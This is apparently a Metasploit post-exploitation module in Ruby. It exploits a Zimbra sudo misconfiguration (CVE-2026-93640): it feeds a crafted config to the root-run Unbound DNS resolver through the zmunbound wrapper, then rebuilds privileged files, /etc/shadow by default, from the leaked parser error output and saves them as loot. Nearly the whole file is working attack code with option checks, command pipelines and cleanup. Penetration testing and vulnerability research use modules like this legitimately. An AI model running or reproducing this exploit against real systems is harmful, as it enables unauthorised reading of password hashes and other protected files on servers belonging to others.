# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'msf/core/post/linux/zimbra'
require 'msf/core/post/linux/zimbra/unbound'
require 'msf/core/exploit/remote/http/zimbra/loot'

class MetasploitModule < Msf::Post
  include Msf::Exploit::Remote::HTTP::Zimbra::Loot
  include Msf::Post::Linux::Zimbra

  PARSER_TIMEOUT = 10

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Zimbra Unbound Privileged File Disclosure',
        'Description' => %q{
          Zimbra installations with the optional DNS cache package grant the
          zimbra account unrestricted sudo access to zmunbound. This module
          supplies a private configuration that includes a selected file and
          forces a configuration error. Root Unbound discloses rejected tokens
          from that file in its parser diagnostics. The module saves those
          diagnostics and a best-effort reconstruction as private local loot.
          Whitespace, comments, recognized configuration words, and empty fields
          may be lost. It does not start a DNS listener or modify the target file.

          This private-configuration technique was confirmed on 10.1.16 and
          10.1.22. Zimbra 10.1.23 blocks wrapper arguments. CVE-2026-93640
          remains exploitable through the replaceable default configuration,
          but this module does not modify that service configuration.
        },
        'Author' => ['Crypto-Cat'], # Discovery, research, PoC, and module implementation
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-93640'],
          ['CWE', '732'],
          ['URL', 'https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93640.md']
        ],
        'DisclosureDate' => '2026-12-02',
        'Platform' => %w[linux unix],
        'SessionTypes' => %w[meterpreter shell],
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [],
          'SideEffects' => [ARTIFACTS_ON_DISK, IOC_IN_LOGS]
        }
      )
    )
    register_options(
      [
        OptBool.new('ALLOW_SHELL_RECORDING', [true, 'Allow raw privileged output in session logs and any data service selected during collection', false]),
        OptString.new('FILEPATH', [true, 'Absolute filename to include through root Unbound', '/etc/shadow']),
        OptString.new('ZIMBRA_BASE', [true, 'Zimbra installation directory', '/opt/zimbra']),
        OptString.new('SUDO_PATH', [true, 'Path to the sudo executable', '/usr/bin/sudo']),
        OptString.new('WRITABLE_DIR', [true, 'Zimbra-owned directory for the temporary configuration', '/opt/zimbra/data/tmp'])
      ]
    )
  end

  def run
    if session.type == 'shell' && !datastore['ALLOW_SHELL_RECORDING']
      fail_with(Failure::BadConfig, 'Shell sessions can record raw privileged output outside private loot; approve the session log and every data-service selection during collection, then set ALLOW_SHELL_RECORDING true, or use Meterpreter')
    end
    reason = option_error
    fail_with(Failure::BadConfig, reason) if reason
    source = datastore['FILEPATH']
    unless Msf::Post::Linux::Zimbra::Unbound.valid_path?(source)
      fail_with(Failure::BadConfig, 'FILEPATH must be one absolute filename without control, quote, backslash, or glob characters')
    end
    fail_with(Failure::BadConfig, reason) if (reason = zimbra_loot_directory_error)
    identity = zimbra_local_identity
    fail_with(Failure::BadConfig, identity[:reason]) unless identity[:status] == :success

    wrapper = ::File.join(datastore['ZIMBRA_BASE'], 'libexec', 'zmunbound')
    unbound = ::File.join(datastore['ZIMBRA_BASE'], 'common', 'sbin', 'unbound')
    [datastore['SUDO_PATH'], wrapper, unbound, '/bin/bash', '/usr/bin/head', '/usr/bin/timeout'].each do |path|
      unless execute_with_status('/usr/bin/test', ['-x', path])[:status] == :success
        fail_with(Failure::NotFound, "Required executable #{path} is unavailable")
      end
    end
    unless read_file(wrapper).to_s.include?(%(exec #{unbound} "$@"))
      fail_with(Failure::NotVulnerable, 'This module requires the zmunbound argument pass-through blocked in 10.1.23; it does not replace the default DNS configuration')
    end

    stage = ::File.join(datastore['WRITABLE_DIR'], ".#{Rex::Text.rand_text_hex(16)}")
    config_path = ::File.join(stage, "#{Rex::Text.rand_text_hex(12)}.conf")
    rule = execute_with_status(datastore['SUDO_PATH'], ['-n', '-u', 'root', '-l', wrapper, '-c', config_path])
    fail_with(Failure::NoAccess, 'sudo did not confirm authorization for the private Unbound configuration') unless rule[:status] == :success
    readable = execute_with_status('/usr/bin/test', ['-r', source])

    owned = false
    begin
      creation = execute_with_status('/bin/mkdir', ['-m', '0700', '--', stage])
      if creation[:status] == :unknown
        print_warning("Directory creation was not confirmed; inspect #{stage} before removing it")
      end
      fail_with(Failure::UnexpectedReply, 'Could not create the private configuration directory') unless creation[:status] == :success
      owned = true
      marker = Rex::Text.rand_text_alpha_lower(24)
      config = Msf::Post::Linux::Zimbra::Unbound.read_config(source, marker)
      unless write_file(config_path, config) && read_file(config_path) == config
        fail_with(Failure::UnexpectedReply, 'The temporary Unbound configuration could not be verified')
      end

      print_status("Reading #{source.inspect} through the privileged configuration parser")
      command = Shellwords.join(['/usr/bin/timeout', '--signal=TERM', '--kill-after=2s', "#{PARSER_TIMEOUT}s", datastore['SUDO_PATH'], '-n', '-u', 'root', wrapper, '-c', config_path])
      # Bound bytes before the session transport buffers them. pipefail keeps
      # Unbound's expected parse-error exit distinct from a timeout or SIGPIPE.
      pipeline = "#{command} 2>&1 | /usr/bin/head -c #{Msf::Post::Linux::Zimbra::Unbound::MAX_PARSER_BYTES + 1}"
      result = execute_with_status('/bin/bash', ['-o', 'pipefail', '-c', pipeline], timeout: PARSER_TIMEOUT + 10)
      if result[:output].to_s.bytesize > Msf::Post::Linux::Zimbra::Unbound::MAX_PARSER_BYTES
        fail_with(Failure::UnexpectedReply, 'Unbound output exceeded the byte limit')
      end
      unless result[:status] == :failed && result[:code] == 1
        fail_with(Failure::UnexpectedReply, 'Unbound did not confirm its expected configuration-error exit')
      end
      recovered = Msf::Post::Linux::Zimbra::Unbound.parse_errors(source, config_path, marker, result[:output])

      raw = save_disclosure('zimbra.unbound.diagnostics', 'text/plain', result[:output], 'unbound-diagnostics.txt', "Unbound parser diagnostics for #{source}") do |path|
        print_good("Parser diagnostics saved to #{path}")
      end
      zimbra_print_loot_warning(raw)
      text = save_disclosure('zimbra.unbound.reconstructed', 'application/octet-stream', recovered[:reconstructed], ::File.basename(source), "Best-effort Unbound reconstruction of #{source}") do |path|
        print_good("Recovered tokens from #{recovered[:lines].length} source lines; reconstruction saved to #{path}")
      end
      zimbra_print_loot_warning(text)
      if readable[:status] == :failed && readable[:code] == 1
        report_vuln(host: session.session_host, name: name, refs: references, info: 'Root Unbound disclosed tokens from a file unreadable by the zimbra account')
      end
    ensure
      if owned
        execute_with_status('/bin/rm', ['-f', '--', config_path])
        cleanup = execute_with_status('/bin/rmdir', ['--', stage])
        print_warning("Could not confirm removal of #{stage}") unless cleanup[:status] == :success
      end
    end
  rescue Msf::Post::Linux::Zimbra::Unbound::ParseError => e
    fail_with(Failure::UnexpectedReply, e.message)
  rescue IOError, Rex::SocketError, Rex::TimeoutError, Rex::Post::Meterpreter::RequestError, Errno::EPIPE => e
    fail_with(Failure::Unreachable, "The session failed during Unbound file disclosure (#{e.class})")
  end

  private

  def save_disclosure(type, content_type, data, filename, description, &)
    zimbra_store_loot(type, content_type, session, data, filename, description, &)
  rescue IOError, SystemCallError => e
    fail_with(Failure::BadConfig, "Could not save the recovered data locally (#{e.class})")
  end
end
